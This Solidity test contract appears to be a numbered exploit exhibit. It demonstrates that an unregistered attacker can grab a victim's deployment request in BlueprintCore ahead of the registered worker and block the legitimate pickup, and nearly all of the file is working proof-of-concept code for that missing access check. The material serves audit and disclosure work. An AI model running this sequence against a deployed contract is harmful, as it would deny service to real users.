// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import {BlueprintCore} from "../src/BlueprintCore.sol";

contract Exploit_446_L11_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER = address(0x1234);
    address internal constant VICTIM = address(0x5678);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Legitimate worker registers a public key (normal setup).
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"02abcdef");

        // Attacker has no worker registration.
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker unexpectedly registered");

        // Victim creates two issued deployment requests.
        bytes32 pid1 = keccak256("project-one");
        bytes32 pid2 = keccak256("project-two");
        vm.startPrank(VICTIM);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal-one", "https://srv.example");
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal-two", "https://srv.example");
        vm.stopPrank();

        // Before probe: registered worker legitimately picks up request 1.
        vm.startPrank(WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid1, req1))
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate pickup failed before attack");

        // Attack: unregistered attacker picks up request 2 first.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After probe: worker tries a fresh pickup of request 2, now blocked.
        vm.startPrank(WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, req2))
        );
        vm.stopPrank();
        assertFalse(okAfter, "worker pickup not blocked by attacker");
    }
}
